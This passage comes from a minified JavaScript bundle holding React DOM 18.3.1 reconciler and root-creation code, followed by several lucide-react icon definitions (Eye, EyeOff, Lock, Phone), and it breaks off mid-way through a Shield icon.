function Uf(e, t, n, r) {
  do
      rn();
  while (ot !== null);
  if (I & 6)
      throw Error(y(327));
  n = e.finishedWork;
  var l = e.finishedLanes;
  if (n === null)
      return null;
  if (e.finishedWork = null,
  e.finishedLanes = 0,
  n === e.current)
      throw Error(y(177));
  e.callbackNode = null,
  e.callbackPriority = 0;
  var i = n.lanes | n.childLanes;
  if (yd(e, i),
  e === b && (X = b = null,
  ne = 0),
  !(n.subtreeFlags & 2064) && !(n.flags & 2064) || Er || (Er = !0,
  dc($r, function() {
      return rn(),
      null
  })),
  i = (n.flags & 15990) !== 0,
  n.subtreeFlags & 15990 || i) {
      i = Pe.transition,
      Pe.transition = null;
      var o = O;
      O = 1;
      var u = I;
      I |= 4,
      Oo.current = null,
      Rf(e, n),
      nc(n, e),
      lf(ji),
      Hr = !!Ci,
      ji = Ci = null,
      e.current = n,
      Of(n),
      ad(),
      I = u,
      O = o,
      Pe.transition = i
  } else
      e.current = n;
  if (Er && (Er = !1,
  ot = e,
  ll = l),
  i = e.pendingLanes,
  i === 0 && (ft = null),
  fd(n.stateNode),
  ye(e, Q()),
  t !== null)
      for (r = e.onRecoverableError,
      n = 0; n < t.length; n++)
          l = t[n],
          r(l.value, {
              componentStack: l.stack,
              digest: l.digest
          });
  if (rl)
      throw rl = !1,
      e = Ki,
      Ki = null,
      e;
  return ll & 1 && e.tag !== 0 && rn(),
  i = e.pendingLanes,
  i & 1 ? e === Xi ? Mn++ : (Mn = 0,
  Xi = e) : Mn = 0,
  wt(),
  null
}
function rn() {
  if (ot !== null) {
      var e = Hs(ll)
        , t = Pe.transition
        , n = O;
      try {
          if (Pe.transition = null,
          O = 16 > e ? 16 : e,
          ot === null)
              var r = !1;
          else {
              if (e = ot,
              ot = null,
              ll = 0,
              I & 6)
                  throw Error(y(331));
              var l = I;
              for (I |= 4,
              N = e.current; N !== null; ) {
                  var i = N
                    , o = i.child;
                  if (N.flags & 16) {
                      var u = i.deletions;
                      if (u !== null) {
                          for (var s = 0; s < u.length; s++) {
                              var d = u[s];
                              for (N = d; N !== null; ) {
                                  var v = N;
                                  switch (v.tag) {
                                  case 0:
                                  case 11:
                                  case 15:
                                      Rn(8, v, i)
                                  }
                                  var h = v.child;
                                  if (h !== null)
                                      h.return = v,
                                      N = h;
                                  else
                                      for (; N !== null; ) {
                                          v = N;
                                          var m = v.sibling
                                            , w = v.return;
                                          if (ba(v),
                                          v === d) {
                                              N = null;
                                              break
                                          }
                                          if (m !== null) {
                                              m.return = w,
                                              N = m;
                                              break
                                          }
                                          N = w
                                      }
                              }
                          }
                          var x = i.alternate;
                          if (x !== null) {
                              var S = x.child;
                              if (S !== null) {
                                  x.child = null;
                                  do {
                                      var R = S.sibling;
                                      S.sibling = null,
                                      S = R
                                  } while (S !== null)
                              }
                          }
                          N = i
                      }
                  }
                  if (i.subtreeFlags & 2064 && o !== null)
                      o.return = i,
                      N = o;
                  else
                      e: for (; N !== null; ) {
                          if (i = N,
                          i.flags & 2048)
                              switch (i.tag) {
                              case 0:
                              case 11:
                              case 15:
                                  Rn(9, i, i.return)
                              }
                          var f = i.sibling;
                          if (f !== null) {
                              f.return = i.return,
                              N = f;
                              break e
                          }
                          N = i.return
                      }
              }
              var c = e.current;
              for (N = c; N !== null; ) {
                  o = N;
                  var p = o.child;
                  if (o.subtreeFlags & 2064 && p !== null)
                      p.return = o,
                      N = p;
                  else
                      e: for (o = c; N !== null; ) {
                          if (u = N,
                          u.flags & 2048)
                              try {
                                  switch (u.tag) {
                                  case 0:
                                  case 11:
                                  case 15:
                                      vl(9, u)
                                  }
                              } catch (E) {
                                  B(u, u.return, E)
                              }
                          if (u === o) {
                              N = null;
                              break e
                          }
                          var g = u.sibling;
                          if (g !== null) {
                              g.return = u.return,
                              N = g;
                              break e
                          }
                          N = u.return
                      }
              }
              if (I = l,
              wt(),
              Ve && typeof Ve.onPostCommitFiberRoot == "function")
                  try {
                      Ve.onPostCommitFiberRoot(sl, e)
                  } catch {}
              r = !0
          }
          return r
      } finally {
          O = n,
          Pe.transition = t
      }
  }
  return !1
}
function qu(e, t, n) {
  t = cn(n, t),
  t = Ha(e, t, 1),
  e = dt(e, t, 1),
  t = ce(),
  e !== null && (er(e, 1, t),
  ye(e, t))
}
function B(e, t, n) {
  if (e.tag === 3)
      qu(e, e, n);
  else
      for (; t !== null; ) {
          if (t.tag === 3) {
              qu(t, e, n);
              break
          } else if (t.tag === 1) {
              var r = t.stateNode;
              if (typeof t.type.getDerivedStateFromError == "function" || typeof r.componentDidCatch == "function" && (ft === null || !ft.has(r))) {
                  e = cn(n, e),
                  e = Ba(t, e, 1),
                  t = dt(t, e, 1),
                  e = ce(),
                  t !== null && (er(t, 1, e),
                  ye(t, e));
                  break
              }
          }
          t = t.return
      }
}
function $f(e, t, n) {
  var r = e.pingCache;
  r !== null && r.delete(t),
  t = ce(),
  e.pingedLanes |= e.suspendedLanes & n,
  b === e && (ne & n) === n && (G === 4 || G === 3 && (ne & 130023424) === ne && 500 > Q() - Fo ? Lt(e, 0) : Mo |= n),
  ye(e, t)
}
function ac(e, t) {
  t === 0 && (e.mode & 1 ? (t = pr,
  pr <<= 1,
  !(pr & 130023424) && (pr = 4194304)) : t = 1);
  var n = ce();
  e = Ze(e, t),
  e !== null && (er(e, t, n),
  ye(e, n))
}
function Vf(e) {
  var t = e.memoizedState
    , n = 0;
  t !== null && (n = t.retryLane),
  ac(e, n)
}
function Hf(e, t) {
  var n = 0;
  switch (e.tag) {
  case 13:
      var r = e.stateNode
        , l = e.memoizedState;
      l !== null && (n = l.retryLane);
      break;
  case 19:
      r = e.stateNode;
      break;
  default:
      throw Error(y(314))
  }
  r !== null && r.delete(t),
  ac(e, n)
}
var cc;
cc = function(e, t, n) {
  if (e !== null)
      if (e.memoizedProps !== t.pendingProps || ve.current)
          he = !0;
      else {
          if (!(e.lanes & n) && !(t.flags & 128))
              return he = !1,
              Lf(e, t, n);
          he = !!(e.flags & 131072)
      }
  else
      he = !1,
      D && t.flags & 1048576 && ma(t, Jr, t.index);
  switch (t.lanes = 0,
  t.tag) {
  case 2:
      var r = t.type;
      Rr(e, t),
      e = t.pendingProps;
      var l = on(t, ue.current);
      nn(t, n),
      l = Lo(null, t, r, e, l, n);
      var i = To();
      return t.flags |= 1,
      typeof l == "object" && l !== null && typeof l.render == "function" && l.$$typeof === void 0 ? (t.tag = 1,
      t.memoizedState = null,
      t.updateQueue = null,
      ge(r) ? (i = !0,
      Xr(t)) : i = !1,
      t.memoizedState = l.state !== null && l.state !== void 0 ? l.state : null,
      No(t),
      l.updater = hl,
      t.stateNode = l,
      l._reactInternals = t,
      Mi(t, r, e, n),
      t = Di(null, t, r, !0, i, n)) : (t.tag = 0,
      D && i && go(t),
      ae(null, t, l, n),
      t = t.child),
      t;
  case 16:
      r = t.elementType;
      e: {
          switch (Rr(e, t),
          e = t.pendingProps,
          l = r._init,
          r = l(r._payload),
          t.type = r,
          l = t.tag = Wf(r),
          e = Ie(r, e),
          l) {
          case 0:
              t = Ai(null, t, r, e, n);
              break e;
          case 1:
              t = Hu(null, t, r, e, n);
              break e;
          case 11:
              t = $u(null, t, r, e, n);
              break e;
          case 14:
              t = Vu(null, t, r, Ie(r.type, e), n);
              break e
          }
          throw Error(y(306, r, ""))
      }
      return t;
  case 0:
      return r = t.type,
      l = t.pendingProps,
      l = t.elementType === r ? l : Ie(r, l),
      Ai(e, t, r, l, n);
  case 1:
      return r = t.type,
      l = t.pendingProps,
      l = t.elementType === r ? l : Ie(r, l),
      Hu(e, t, r, l, n);
  case 3:
      e: {
          if (Xa(t),
          e === null)
              throw Error(y(387));
          r = t.pendingProps,
          i = t.memoizedState,
          l = i.element,
          xa(e, t),
          qr(t, r, null, n);
          var o = t.memoizedState;
          if (r = o.element,
          i.isDehydrated)
              if (i = {
                  element: r,
                  isDehydrated: !1,
                  cache: o.cache,
                  pendingSuspenseBoundaries: o.pendingSuspenseBoundaries,
                  transitions: o.transitions
              },
              t.updateQueue.baseState = i,
              t.memoizedState = i,
              t.flags & 256) {
                  l = cn(Error(y(423)), t),
                  t = Bu(e, t, r, n, l);
                  break e
              } else if (r !== l) {
                  l = cn(Error(y(424)), t),
                  t = Bu(e, t, r, n, l);
                  break e
              } else
                  for (xe = ct(t.stateNode.containerInfo.firstChild),
                  Se = t,
                  D = !0,
                  Oe = null,
                  n = ya(t, null, r, n),
                  t.child = n; n; )
                      n.flags = n.flags & -3 | 4096,
                      n = n.sibling;
          else {
              if (un(),
              r === l) {
                  t = qe(e, t, n);
                  break e
              }
              ae(e, t, r, n)
          }
          t = t.child
      }
      return t;
  case 5:
      return Sa(t),
      e === null && Ii(t),
      r = t.type,
      l = t.pendingProps,
      i = e !== null ? e.memoizedProps : null,
      o = l.children,
      _i(r, l) ? o = null : i !== null && _i(r, i) && (t.flags |= 32),
      Ka(e, t),
      ae(e, t, o, n),
      t.child;
  case 6:
      return e === null && Ii(t),
      null;
  case 13:
      return Ya(e, t, n);
  case 4:
      return Co(t, t.stateNode.containerInfo),
      r = t.pendingProps,
      e === null ? t.child = sn(t, null, r, n) : ae(e, t, r, n),
      t.child;
  case 11:
      return r = t.type,
      l = t.pendingProps,
      l = t.elementType === r ? l : Ie(r, l),
      $u(e, t, r, l, n);
  case 7:
      return ae(e, t, t.pendingProps, n),
      t.child;
  case 8:
      return ae(e, t, t.pendingProps.children, n),
      t.child;
  case 12:
      return ae(e, t, t.pendingProps.children, n),
      t.child;
  case 10:
      e: {
          if (r = t.type._context,
          l = t.pendingProps,
          i = t.memoizedProps,
          o = l.value,
          M(Gr, r._currentValue),
          r._currentValue = o,
          i !== null)
              if (Ae(i.value, o)) {
                  if (i.children === l.children && !ve.current) {
                      t = qe(e, t, n);
                      break e
                  }
              } else
                  for (i = t.child,
                  i !== null && (i.return = t); i !== null; ) {
                      var u = i.dependencies;
                      if (u !== null) {
                          o = i.child;
                          for (var s = u.firstContext; s !== null; ) {
                              if (s.context === r) {
                                  if (i.tag === 1) {
                                      s = Ye(-1, n & -n),
                                      s.tag = 2;
                                      var d = i.updateQueue;
                                      if (d !== null) {
                                          d = d.shared;
                                          var v = d.pending;
                                          v === null ? s.next = s : (s.next = v.next,
                                          v.next = s),
                                          d.pending = s
                                      }
                                  }
                                  i.lanes |= n,
                                  s = i.alternate,
                                  s !== null && (s.lanes |= n),
                                  Ri(i.return, n, t),
                                  u.lanes |= n;
                                  break
                              }
                              s = s.next
                          }
                      } else if (i.tag === 10)
                          o = i.type === t.type ? null : i.child;
                      else if (i.tag === 18) {
                          if (o = i.return,
                          o === null)
                              throw Error(y(341));
                          o.lanes |= n,
                          u = o.alternate,
                          u !== null && (u.lanes |= n),
                          Ri(o, n, t),
                          o = i.sibling
                      } else
                          o = i.child;
                      if (o !== null)
                          o.return = i;
                      else
                          for (o = i; o !== null; ) {
                              if (o === t) {
                                  o = null;
                                  break
                              }
                              if (i = o.sibling,
                              i !== null) {
                                  i.return = o.return,
                                  o = i;
                                  break
                              }
                              o = o.return
                          }
                      i = o
                  }
          ae(e, t, l.children, n),
          t = t.child
      }
      return t;
  case 9:
      return l = t.type,
      r = t.pendingProps.children,
      nn(t, n),
      l = Le(l),
      r = r(l),
      t.flags |= 1,
      ae(e, t, r, n),
      t.child;
  case 14:
      return r = t.type,
      l = Ie(r, t.pendingProps),
      l = Ie(r.type, l),
      Vu(e, t, r, l, n);
  case 15:
      return Wa(e, t, t.type, t.pendingProps, n);
  case 17:
      return r = t.type,
      l = t.pendingProps,
      l = t.elementType === r ? l : Ie(r, l),
      Rr(e, t),
      t.tag = 1,
      ge(r) ? (e = !0,
      Xr(t)) : e = !1,
      nn(t, n),
      Va(t, r, l),
      Mi(t, r, l, n),
      Di(null, t, r, !0, e, n);
  case 19:
      return Ja(e, t, n);
  case 22:
      return Qa(e, t, n)
  }
  throw Error(y(156, t.tag))
}
;
function dc(e, t) {
  return Ds(e, t)
}
function Bf(e, t, n, r) {
  this.tag = e,
  this.key = n,
  this.sibling = this.child = this.return = this.stateNode = this.type = this.elementType = null,
  this.index = 0,
  this.ref = null,
  this.pendingProps = t,
  this.dependencies = this.memoizedState = this.updateQueue = this.memoizedProps = null,
  this.mode = r,
  this.subtreeFlags = this.flags = 0,
  this.deletions = null,
  this.childLanes = this.lanes = 0,
  this.alternate = null
}
function _e(e, t, n, r) {
  return new Bf(e,t,n,r)
}
function $o(e) {
  return e = e.prototype,
  !(!e || !e.isReactComponent)
}
function Wf(e) {
  if (typeof e == "function")
      return $o(e) ? 1 : 0;
  if (e != null) {
      if (e = e.$$typeof,
      e === lo)
          return 11;
      if (e === io)
          return 14
  }
  return 2
}
function mt(e, t) {
  var n = e.alternate;
  return n === null ? (n = _e(e.tag, t, e.key, e.mode),
  n.elementType = e.elementType,
  n.type = e.type,
  n.stateNode = e.stateNode,
  n.alternate = e,
  e.alternate = n) : (n.pendingProps = t,
  n.type = e.type,
  n.flags = 0,
  n.subtreeFlags = 0,
  n.deletions = null),
  n.flags = e.flags & 14680064,
  n.childLanes = e.childLanes,
  n.lanes = e.lanes,
  n.child = e.child,
  n.memoizedProps = e.memoizedProps,
  n.memoizedState = e.memoizedState,
  n.updateQueue = e.updateQueue,
  t = e.dependencies,
  n.dependencies = t === null ? null : {
      lanes: t.lanes,
      firstContext: t.firstContext
  },
  n.sibling = e.sibling,
  n.index = e.index,
  n.ref = e.ref,
  n
}
function Fr(e, t, n, r, l, i) {
  var o = 2;
  if (r = e,
  typeof e == "function")
      $o(e) && (o = 1);
  else if (typeof e == "string")
      o = 5;
  else
      e: switch (e) {
      case Vt:
          return Tt(n.children, l, i, t);
      case ro:
          o = 8,
          l |= 8;
          break;
      case ii:
          return e = _e(12, n, t, l | 2),
          e.elementType = ii,
          e.lanes = i,
          e;
      case oi:
          return e = _e(13, n, t, l),
          e.elementType = oi,
          e.lanes = i,
          e;
      case ui:
          return e = _e(19, n, t, l),
          e.elementType = ui,
          e.lanes = i,
          e;
      case Ss:
          return yl(n, l, i, t);
      default:
          if (typeof e == "object" && e !== null)
              switch (e.$$typeof) {
              case ws:
                  o = 10;
                  break e;
              case xs:
                  o = 9;
                  break e;
              case lo:
                  o = 11;
                  break e;
              case io:
                  o = 14;
                  break e;
              case tt:
                  o = 16,
                  r = null;
                  break e
              }
          throw Error(y(130, e == null ? e : typeof e, ""))
      }
  return t = _e(o, n, t, l),
  t.elementType = e,
  t.type = r,
  t.lanes = i,
  t
}
function Tt(e, t, n, r) {
  return e = _e(7, e, r, t),
  e.lanes = n,
  e
}
function yl(e, t, n, r) {
  return e = _e(22, e, r, t),
  e.elementType = Ss,
  e.lanes = n,
  e.stateNode = {
      isHidden: !1
  },
  e
}
function Jl(e, t, n) {
  return e = _e(6, e, null, t),
  e.lanes = n,
  e
}
function Gl(e, t, n) {
  return t = _e(4, e.children !== null ? e.children : [], e.key, t),
  t.lanes = n,
  t.stateNode = {
      containerInfo: e.containerInfo,
      pendingChildren: null,
      implementation: e.implementation
  },
  t
}
function Qf(e, t, n, r, l) {
  this.tag = t,
  this.containerInfo = e,
  this.finishedWork = this.pingCache = this.current = this.pendingChildren = null,
  this.timeoutHandle = -1,
  this.callbackNode = this.pendingContext = this.context = null,
  this.callbackPriority = 0,
  this.eventTimes = Tl(0),
  this.expirationTimes = Tl(-1),
  this.entangledLanes = this.finishedLanes = this.mutableReadLanes = this.expiredLanes = this.pingedLanes = this.suspendedLanes = this.pendingLanes = 0,
  this.entanglements = Tl(0),
  this.identifierPrefix = r,
  this.onRecoverableError = l,
  this.mutableSourceEagerHydrationData = null
}
function Vo(e, t, n, r, l, i, o, u, s) {
  return e = new Qf(e,t,n,u,s),
  t === 1 ? (t = 1,
  i === !0 && (t |= 8)) : t = 0,
  i = _e(3, null, null, t),
  e.current = i,
  i.stateNode = e,
  i.memoizedState = {
      element: r,
      isDehydrated: n,
      cache: null,
      transitions: null,
      pendingSuspenseBoundaries: null
  },
  No(i),
  e
}
function Kf(e, t, n) {
  var r = 3 < arguments.length && arguments[3] !== void 0 ? arguments[3] : null;
  return {
      $$typeof: $t,
      key: r == null ? null : "" + r,
      children: e,
      containerInfo: t,
      implementation: n
  }
}
function fc(e) {
  if (!e)
      return vt;
  e = e._reactInternals;
  e: {
      if (At(e) !== e || e.tag !== 1)
          throw Error(y(170));
      var t = e;
      do {
          switch (t.tag) {
          case 3:
              t = t.stateNode.context;
              break e;
          case 1:
              if (ge(t.type)) {
                  t = t.stateNode.__reactInternalMemoizedMergedChildContext;
                  break e
              }
          }
          t = t.return
      } while (t !== null);
      throw Error(y(171))
  }
  if (e.tag === 1) {
      var n = e.type;
      if (ge(n))
          return fa(e, n, t)
  }
  return t
}
function pc(e, t, n, r, l, i, o, u, s) {
  return e = Vo(n, r, !0, e, l, i, o, u, s),
  e.context = fc(null),
  n = e.current,
  r = ce(),
  l = pt(n),
  i = Ye(r, l),
  i.callback = t ?? null,
  dt(n, i, l),
  e.current.lanes = l,
  er(e, l, r),
  ye(e, r),
  e
}
function wl(e, t, n, r) {
  var l = t.current
    , i = ce()
    , o = pt(l);
  return n = fc(n),
  t.context === null ? t.context = n : t.pendingContext = n,
  t = Ye(i, o),
  t.payload = {
      element: e
  },
  r = r === void 0 ? null : r,
  r !== null && (t.callback = r),
  e = dt(l, t, o),
  e !== null && (Fe(e, l, o, i),
  Tr(e, l, o)),
  o
}
function ol(e) {
  if (e = e.current,
  !e.child)
      return null;
  switch (e.child.tag) {
  case 5:
      return e.child.stateNode;
  default:
      return e.child.stateNode
  }
}
function bu(e, t) {
  if (e = e.memoizedState,
  e !== null && e.dehydrated !== null) {
      var n = e.retryLane;
      e.retryLane = n !== 0 && n < t ? n : t
  }
}
function Ho(e, t) {
  bu(e, t),
  (e = e.alternate) && bu(e, t)
}
function Xf() {
  return null
}
var mc = typeof reportError == "function" ? reportError : function(e) {
  console.error(e)
}
;
function Bo(e) {
  this._internalRoot = e
}
xl.prototype.render = Bo.prototype.render = function(e) {
  var t = this._internalRoot;
  if (t === null)
      throw Error(y(409));
  wl(e, t, null, null)
}
;
xl.prototype.unmount = Bo.prototype.unmount = function() {
  var e = this._internalRoot;
  if (e !== null) {
      this._internalRoot = null;
      var t = e.containerInfo;
      Mt(function() {
          wl(null, e, null, null)
      }),
      t[Ge] = null
  }
}
;
function xl(e) {
  this._internalRoot = e
}
xl.prototype.unstable_scheduleHydration = function(e) {
  if (e) {
      var t = Qs();
      e = {
          blockedOn: null,
          target: e,
          priority: t
      };
      for (var n = 0; n < rt.length && t !== 0 && t < rt[n].priority; n++)
          ;
      rt.splice(n, 0, e),
      n === 0 && Xs(e)
  }
}
;
function Wo(e) {
  return !(!e || e.nodeType !== 1 && e.nodeType !== 9 && e.nodeType !== 11)
}
function Sl(e) {
  return !(!e || e.nodeType !== 1 && e.nodeType !== 9 && e.nodeType !== 11 && (e.nodeType !== 8 || e.nodeValue !== " react-mount-point-unstable "))
}
function es() {}
function Yf(e, t, n, r, l) {
  if (l) {
      if (typeof r == "function") {
          var i = r;
          r = function() {
              var d = ol(o);
              i.call(d)
          }
      }
      var o = pc(t, r, e, 0, null, !1, !1, "", es);
      return e._reactRootContainer = o,
      e[Ge] = o.current,
      Wn(e.nodeType === 8 ? e.parentNode : e),
      Mt(),
      o
  }
  for (; l = e.lastChild; )
      e.removeChild(l);
  if (typeof r == "function") {
      var u = r;
      r = function() {
          var d = ol(s);
          u.call(d)
      }
  }
  var s = Vo(e, 0, !1, null, null, !1, !1, "", es);
  return e._reactRootContainer = s,
  e[Ge] = s.current,
  Wn(e.nodeType === 8 ? e.parentNode : e),
  Mt(function() {
      wl(t, s, n, r)
  }),
  s
}
function kl(e, t, n, r, l) {
  var i = n._reactRootContainer;
  if (i) {
      var o = i;
      if (typeof l == "function") {
          var u = l;
          l = function() {
              var s = ol(o);
              u.call(s)
          }
      }
      wl(t, o, e, l)
  } else
      o = Yf(n, t, e, l, r);
  return ol(o)
}
Bs = function(e) {
  switch (e.tag) {
  case 3:
      var t = e.stateNode;
      if (t.current.memoizedState.isDehydrated) {
          var n = Cn(t.pendingLanes);
          n !== 0 && (so(t, n | 1),
          ye(t, Q()),
          !(I & 6) && (dn = Q() + 500,
          wt()))
      }
      break;
  case 13:
      Mt(function() {
          var r = Ze(e, 1);
          if (r !== null) {
              var l = ce();
              Fe(r, e, 1, l)
          }
      }),
      Ho(e, 1)
  }
}
;
ao = function(e) {
  if (e.tag === 13) {
      var t = Ze(e, 134217728);
      if (t !== null) {
          var n = ce();
          Fe(t, e, 134217728, n)
      }
      Ho(e, 134217728)
  }
}
;
Ws = function(e) {
  if (e.tag === 13) {
      var t = pt(e)
        , n = Ze(e, t);
      if (n !== null) {
          var r = ce();
          Fe(n, e, t, r)
      }
      Ho(e, t)
  }
}
;
Qs = function() {
  return O
}
;
Ks = function(e, t) {
  var n = O;
  try {
      return O = e,
      t()
  } finally {
      O = n
  }
}
;
gi = function(e, t, n) {
  switch (t) {
  case "input":
      if (ci(e, n),
      t = n.name,
      n.type === "radio" && t != null) {
          for (n = e; n.parentNode; )
              n = n.parentNode;
          for (n = n.querySelectorAll("input[name=" + JSON.stringify("" + t) + '][type="radio"]'),
          t = 0; t < n.length; t++) {
              var r = n[t];
              if (r !== e && r.form === e.form) {
                  var l = fl(r);
                  if (!l)
                      throw Error(y(90));
                  Es(r),
                  ci(r, l)
              }
          }
      }
      break;
  case "textarea":
      Cs(e, n);
      break;
  case "select":
      t = n.value,
      t != null && qt(e, !!n.multiple, t, !1)
  }
}
;
Is = Ao;
Rs = Mt;
var Jf = {
  usingClientEntryPoint: !1,
  Events: [nr, Qt, fl, Ts, zs, Ao]
}
, kn = {
  findFiberByHostInstance: jt,
  bundleType: 0,
  version: "18.3.1",
  rendererPackageName: "react-dom"
}
, Gf = {
  bundleType: kn.bundleType,
  version: kn.version,
  rendererPackageName: kn.rendererPackageName,
  rendererConfig: kn.rendererConfig,
  overrideHookState: null,
  overrideHookStateDeletePath: null,
  overrideHookStateRenamePath: null,
  overrideProps: null,
  overridePropsDeletePath: null,
  overridePropsRenamePath: null,
  setErrorHandler: null,
  setSuspenseHandler: null,
  scheduleUpdate: null,
  currentDispatcherRef: be.ReactCurrentDispatcher,
  findHostInstanceByFiber: function(e) {
      return e = Fs(e),
      e === null ? null : e.stateNode
  },
  findFiberByHostInstance: kn.findFiberByHostInstance || Xf,
  findHostInstancesForRefresh: null,
  scheduleRefresh: null,
  scheduleRoot: null,
  setRefreshHandler: null,
  getCurrentFiber: null,
  reconcilerVersion: "18.3.1-next-f1338f8080-20240426"
};
if (typeof __REACT_DEVTOOLS_GLOBAL_HOOK__ < "u") {
  var Nr = __REACT_DEVTOOLS_GLOBAL_HOOK__;
  if (!Nr.isDisabled && Nr.supportsFiber)
      try {
          sl = Nr.inject(Gf),
          Ve = Nr
      } catch {}
}
Ee.__SECRET_INTERNALS_DO_NOT_USE_OR_YOU_WILL_BE_FIRED = Jf;
Ee.createPortal = function(e, t) {
  var n = 2 < arguments.length && arguments[2] !== void 0 ? arguments[2] : null;
  if (!Wo(t))
      throw Error(y(200));
  return Kf(e, t, null, n)
}
;
Ee.createRoot = function(e, t) {
  if (!Wo(e))
      throw Error(y(299));
  var n = !1
    , r = ""
    , l = mc;
  return t != null && (t.unstable_strictMode === !0 && (n = !0),
  t.identifierPrefix !== void 0 && (r = t.identifierPrefix),
  t.onRecoverableError !== void 0 && (l = t.onRecoverableError)),
  t = Vo(e, 1, !1, null, null, n, !1, r, l),
  e[Ge] = t.current,
  Wn(e.nodeType === 8 ? e.parentNode : e),
  new Bo(t)
}
;
Ee.findDOMNode = function(e) {
  if (e == null)
      return null;
  if (e.nodeType === 1)
      return e;
  var t = e._reactInternals;
  if (t === void 0)
      throw typeof e.render == "function" ? Error(y(188)) : (e = Object.keys(e).join(","),
      Error(y(268, e)));
  return e = Fs(t),
  e = e === null ? null : e.stateNode,
  e
}
;
Ee.flushSync = function(e) {
  return Mt(e)
}
;
Ee.hydrate = function(e, t, n) {
  if (!Sl(t))
      throw Error(y(200));
  return kl(null, e, t, !0, n)
}
;
Ee.hydrateRoot = function(e, t, n) {
  if (!Wo(e))
      throw Error(y(405));
  var r = n != null && n.hydratedSources || null
    , l = !1
    , i = ""
    , o = mc;
  if (n != null && (n.unstable_strictMode === !0 && (l = !0),
  n.identifierPrefix !== void 0 && (i = n.identifierPrefix),
  n.onRecoverableError !== void 0 && (o = n.onRecoverableError)),
  t = pc(t, null, e, 1, n ?? null, l, !1, i, o),
  e[Ge] = t.current,
  Wn(e),
  r)
      for (e = 0; e < r.length; e++)
          n = r[e],
          l = n._getVersion,
          l = l(n._source),
          t.mutableSourceEagerHydrationData == null ? t.mutableSourceEagerHydrationData = [n, l] : t.mutableSourceEagerHydrationData.push(n, l);
  return new xl(t)
}
;
Ee.render = function(e, t, n) {
  if (!Sl(t))
      throw Error(y(200));
  return kl(null, e, t, !1, n)
}
;
Ee.unmountComponentAtNode = function(e) {
  if (!Sl(e))
      throw Error(y(40));
  return e._reactRootContainer ? (Mt(function() {
      kl(null, null, e, !1, function() {
          e._reactRootContainer = null,
          e[Ge] = null
      })
  }),
  !0) : !1
}
;
Ee.unstable_batchedUpdates = Ao;
Ee.unstable_renderSubtreeIntoContainer = function(e, t, n, r) {
  if (!Sl(n))
      throw Error(y(200));
  if (e == null || e._reactInternals === void 0)
      throw Error(y(38));
  return kl(e, t, n, !1, r)
}
;
Ee.version = "18.3.1-next-f1338f8080-20240426";
function hc() {
  if (!(typeof __REACT_DEVTOOLS_GLOBAL_HOOK__ > "u" || typeof __REACT_DEVTOOLS_GLOBAL_HOOK__.checkDCE != "function"))
      try {
          __REACT_DEVTOOLS_GLOBAL_HOOK__.checkDCE(hc)
      } catch (e) {
          console.error(e)
      }
}
hc(),
hs.exports = Ee;
var Zf = hs.exports, vc, ts = Zf;
vc = ts.createRoot,
ts.hydrateRoot;
/**
* @license lucide-react v0.344.0 - ISC
*
* This source code is licensed under the ISC license.
* See the LICENSE file in the root directory of this source tree.
*/
var qf = {
  xmlns: "http://www.w3.org/2000/svg",
  width: 24,
  height: 24,
  viewBox: "0 0 24 24",
  fill: "none",
  stroke: "currentColor",
  strokeWidth: 2,
  strokeLinecap: "round",
  strokeLinejoin: "round"
};
/**
* @license lucide-react v0.344.0 - ISC
*
* This source code is licensed under the ISC license.
* See the LICENSE file in the root directory of this source tree.
*/
const bf = e => e.replace(/([a-z0-9])([A-Z])/g, "$1-$2").toLowerCase().trim()
, Dt = (e, t) => {
  const n = K.forwardRef( ({color: r="currentColor", size: l=24, strokeWidth: i=2, absoluteStrokeWidth: o, className: u="", children: s, ...d}, v) => K.createElement("svg", {
      ref: v,
      ...qf,
      width: l,
      height: l,
      stroke: r,
      strokeWidth: o ? Number(i) * 24 / Number(l) : i,
      className: ["lucide", `lucide-${bf(e)}`, u].join(" "),
      ...d
  }, [...t.map( ([h,m]) => K.createElement(h, m)), ...Array.isArray(s) ? s : [s]]));
  return n.displayName = `${e}`,
  n
}
;
/**
* @license lucide-react v0.344.0 - ISC
*
* This source code is licensed under the ISC license.
* See the LICENSE file in the root directory of this source tree.
*/
const Zl = Dt("ChevronDown", [["path", {
  d: "m6 9 6 6 6-6",
  key: "qrunsl"
}]]);
/**
* @license lucide-react v0.344.0 - ISC
*
* This source code is licensed under the ISC license.
* See the LICENSE file in the root directory of this source tree.
*/
const ep = Dt("EyeOff", [["path", {
  d: "M9.88 9.88a3 3 0 1 0 4.24 4.24",
  key: "1jxqfv"
}], ["path", {
  d: "M10.73 5.08A10.43 10.43 0 0 1 12 5c7 0 10 7 10 7a13.16 13.16 0 0 1-1.67 2.68",
  key: "9wicm4"
}], ["path", {
  d: "M6.61 6.61A13.526 13.526 0 0 0 2 12s3 7 10 7a9.74 9.74 0 0 0 5.39-1.61",
  key: "1jreej"
}], ["line", {
  x1: "2",
  x2: "22",
  y1: "2",
  y2: "22",
  key: "a6p6uj"
}]]);
/**
* @license lucide-react v0.344.0 - ISC
*
* This source code is licensed under the ISC license.
* See the LICENSE file in the root directory of this source tree.
*/
const tp = Dt("Eye", [["path", {
  d: "M2 12s3-7 10-7 10 7 10 7-3 7-10 7-10-7-10-7Z",
  key: "rwhkz3"
}], ["circle", {
  cx: "12",
  cy: "12",
  r: "3",
  key: "1v7zrd"
}]]);
/**
* @license lucide-react v0.344.0 - ISC
*
* This source code is licensed under the ISC license.
* See the LICENSE file in the root directory of this source tree.
*/
const ns = Dt("Lock", [["rect", {
  width: "18",
  height: "11",
  x: "3",
  y: "11",
  rx: "2",
  ry: "2",
  key: "1w4ew1"
}], ["path", {
  d: "M7 11V7a5 5 0 0 1 10 0v4",
  key: "fwvmzm"
}]]);
/**
* @license lucide-react v0.344.0 - ISC
*
* This source code is licensed under the ISC license.
* See the LICENSE file in the root directory of this source tree.
*/
const np = Dt("Phone", [["path", {
  d: "M22 16.92v3a2 2 0 0 1-2.18 2 19.79 19.79 0 0 1-8.63-3.07 19.5 19.5 0 0 1-6-6 19.79 19.79 0 0 1-3.07-8.67A2 2 0 0 1 4.11 2h3a2 2 0 0 1 2 1.72 12.84 12.84 0 0 0 .7 2.81 2 2 0 0 1-.45 2.11L8.09 9.91a16 16 0 0 0 6 6l1.27-1.27a2 2 0 0 1 2.11-.45 12.84 12.84 0 0 0 2.81.7A2 2 0 0 1 22 16.92z",
  key: "foiqr5"
}]]);
/**
* @license lucide-react v0.344.0 - ISC
*
* This source code is licensed under the ISC license.
* See the LICENSE file in the root directory of this source tree.
*/
const ql = Dt("Shield", [["path", {
